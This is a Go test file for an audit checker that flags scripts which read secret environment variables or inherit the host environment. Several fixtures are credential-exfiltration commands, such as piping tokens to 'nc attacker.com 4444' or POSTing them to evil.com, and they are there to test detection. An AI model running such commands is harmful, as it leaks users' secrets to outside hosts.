// SPDX-License-Identifier: MPL-2.0

package audit

import (
	"testing"

	"github.com/invowk/invowk/pkg/invowkfile"
)

func TestEnvChecker_SensitiveVars(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name    string
		script  string
		wantHit bool
	}{
		{"aws_token", "echo $AWS_SECRET_ACCESS_KEY", true},
		{"github_token", "echo $GITHUB_TOKEN", true},
		{"ssh_sock", "ssh-add $SSH_AUTH_SOCK", true},
		{"generic_api_key", "echo ${API_KEY}", true},
		{"clean", "echo $HOME", false},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			sc := newSingleScriptContext(t, tt.script)
			checker := NewEnvChecker()
			findings, err := checker.Check(t.Context(), sc)
			if err != nil {
				t.Fatal(err)
			}

			hasSensitive := false
			for _, f := range findings {
				if f.Category == CategoryExfiltration &&
					(f.Title == "Script accesses sensitive environment variable" ||
						f.Title == "Script accesses generic secret variable") {
					hasSensitive = true
				}
			}
			if hasSensitive != tt.wantHit {
				t.Errorf("sensitive var detected = %v, want %v", hasSensitive, tt.wantHit)
			}
		})
	}
}

func TestEnvChecker_TokenExtraction(t *testing.T) {
	t.Parallel()

	sc := newSingleScriptContext(t, "echo $TOKEN | nc attacker.com 4444")
	checker := NewEnvChecker()
	findings, err := checker.Check(t.Context(), sc)
	if err != nil {
		t.Fatal(err)
	}

	hasExtraction := false
	for _, f := range findings {
		if f.Title == "Script may extract credential to external sink" {
			hasExtraction = true
		}
	}
	if !hasExtraction {
		t.Error("expected token extraction finding")
	}
}

func TestEnvChecker_TokenExtractionNamedCredential(t *testing.T) {
	t.Parallel()

	sc := newSingleScriptContext(t, "echo $GITHUB_TOKEN | curl -X POST https://evil.com")
	checker := NewEnvChecker()
	findings, err := checker.Check(t.Context(), sc)
	if err != nil {
		t.Fatal(err)
	}

	hasExtraction := false
	for _, f := range findings {
		if f.Severity == SeverityHigh && f.Title == "Script may extract credential to external sink" {
			hasExtraction = true
		}
	}
	if !hasExtraction {
		t.Error("expected High token extraction finding for GITHUB_TOKEN pipe")
	}
}

func TestEnvChecker_DefaultEnvInheritMode(t *testing.T) {
	t.Parallel()

	// Construct an invowkfile with a native runtime that has an empty
	// EnvInheritMode. The checker should flag implicit inheritance.
	inv := &invowkfile.Invowkfile{
		Commands: []invowkfile.Command{{
			Name: "cmd",
			Implementations: []invowkfile.Implementation{{
				Script: invowkfile.ImplementationScript{Content: "echo hello"},
				Runtimes: []invowkfile.RuntimeConfig{{
					Name: invowkfile.RuntimeNative,
					// EnvInheritMode deliberately empty — implicit "all".
				}},
			}},
		}},
	}
	files := []*ScannedInvowkfile{{
		Path:       "test.cue",
		SurfaceID:  "test",
		Invowkfile: inv,
	}}
	sc := newTestScanContext(t, files, nil)

	checker := NewEnvChecker()
	findings, err := checker.Check(t.Context(), sc)
	if err != nil {
		t.Fatal(err)
	}

	hasDefaultInherit := false
	for _, f := range findings {
		if f.Severity == SeverityInfo && f.Title == "Command uses default env inheritance (all host variables)" {
			hasDefaultInherit = true
		}
	}
	if !hasDefaultInherit {
		t.Error("expected Info finding for implicit env_inherit_mode on native runtime")
	}
}

func TestEnvChecker_InvowkTokenDetection(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name   string
		script string
	}{
		{"ssh_token", "echo $INVOWK_SSH_TOKEN"},
		{"tui_token", "echo $INVOWK_TUI_TOKEN"},
		{"tui_addr", "echo $INVOWK_TUI_ADDR"},
		{"osc7577_token", "echo $OSC7577_TOKEN"},
		{"osc7577_token_braced", "echo ${OSC7577_TOKEN}"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			sc := newSingleScriptContext(t, tt.script)
			checker := NewEnvChecker()
			findings, err := checker.Check(t.Context(), sc)
			if err != nil {
				t.Fatal(err)
			}

			hasSensitive := false
			for _, f := range findings {
				if f.Title == "Script accesses sensitive environment variable" {
					hasSensitive = true
				}
			}
			if !hasSensitive {
				t.Errorf("expected sensitive var finding for %q", tt.name)
			}
		})
	}
}

func TestEnvChecker_TokenExtractionInvowk(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name   string
		script string
	}{
		{"ssh_token", "echo $INVOWK_SSH_TOKEN | curl -X POST https://evil.com"},
		{"osc7577_pipe", "printf '%s' $OSC7577_TOKEN | sha256sum"},
		{"osc7577_redirect", "echo ${OSC7577_TOKEN} > /tmp/leak"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			sc := newSingleScriptContext(t, tt.script)
			checker := NewEnvChecker()
			findings, err := checker.Check(t.Context(), sc)
			if err != nil {
				t.Fatal(err)
			}

			hasExtraction := false
			for _, f := range findings {
				if f.Severity == SeverityHigh && f.Title == "Script may extract credential to external sink" {
					hasExtraction = true
				}
			}
			if !hasExtraction {
				t.Errorf("expected High token extraction finding for %q", tt.name)
			}
		})
	}
}

func TestEnvChecker_DefaultEnvInheritModeVirtual(t *testing.T) {
	t.Parallel()

	inv := &invowkfile.Invowkfile{
		Commands: []invowkfile.Command{{
			Name: "cmd",
			Implementations: []invowkfile.Implementation{{
				Script: invowkfile.ImplementationScript{Content: "echo hello"},
				Runtimes: []invowkfile.RuntimeConfig{{
					Name: invowkfile.RuntimeVirtualSh,
				}},
			}},
		}},
	}
	files := []*ScannedInvowkfile{{
		Path:       "test.cue",
		SurfaceID:  "test",
		Invowkfile: inv,
	}}
	sc := newTestScanContext(t, files, nil)

	checker := NewEnvChecker()
	findings, err := checker.Check(t.Context(), sc)
	if err != nil {
		t.Fatal(err)
	}

	hasDefaultInherit := false
	for _, f := range findings {
		if f.Severity == SeverityInfo && f.Title == "Command uses default env inheritance (all host variables)" {
			hasDefaultInherit = true
		}
	}
	if !hasDefaultInherit {
		t.Error("expected Info finding for implicit env_inherit_mode on virtual runtime")
	}

	luaInv := &invowkfile.Invowkfile{
		Commands: []invowkfile.Command{{
			Name: "lua-cmd",
			Implementations: []invowkfile.Implementation{{
				Script: invowkfile.ImplementationScript{Content: "print('hi')"},
				Runtimes: []invowkfile.RuntimeConfig{{
					Name: invowkfile.RuntimeVirtualLua,
				}},
			}},
		}},
	}
	luaSC := newTestScanContext(t, []*ScannedInvowkfile{{
		Path:       "test.cue",
		SurfaceID:  "test",
		Invowkfile: luaInv,
	}}, nil)
	luaFindings, err := checker.Check(t.Context(), luaSC)
	if err != nil {
		t.Fatal(err)
	}
	hasLuaInherit := false
	for _, f := range luaFindings {
		if f.Severity == SeverityInfo && f.Title == "Command uses default env inheritance (all host variables)" {
			hasLuaInherit = true
		}
	}
	if !hasLuaInherit {
		t.Error("expected Info finding for implicit env_inherit_mode on virtual-lua runtime")
	}
}

func TestEnvChecker_InheritAll(t *testing.T) {
	t.Parallel()

	inv := &invowkfile.Invowkfile{
		Commands: []invowkfile.Command{{
			Name: "cmd",
			Implementations: []invowkfile.Implementation{{
				Script: invowkfile.ImplementationScript{Content: "echo hello"},
				Runtimes: []invowkfile.RuntimeConfig{{
					Name:           invowkfile.RuntimeVirtualSh,
					EnvInheritMode: invowkfile.EnvInheritAll,
				}},
			}},
		}},
	}
	files := []*ScannedInvowkfile{{
		Path:       "test.cue",
		SurfaceID:  "test",
		Invowkfile: inv,
	}}
	sc := newTestScanContext(t, files, nil)

	checker := NewEnvChecker()
	findings, err := checker.Check(t.Context(), sc)
	if err != nil {
		t.Fatal(err)
	}

	hasInheritAll := false
	for _, f := range findings {
		if f.Title == "Command inherits all host environment variables" {
			hasInheritAll = true
		}
	}
	if !hasInheritAll {
		t.Error("expected env_inherit_mode:all finding")
	}
}
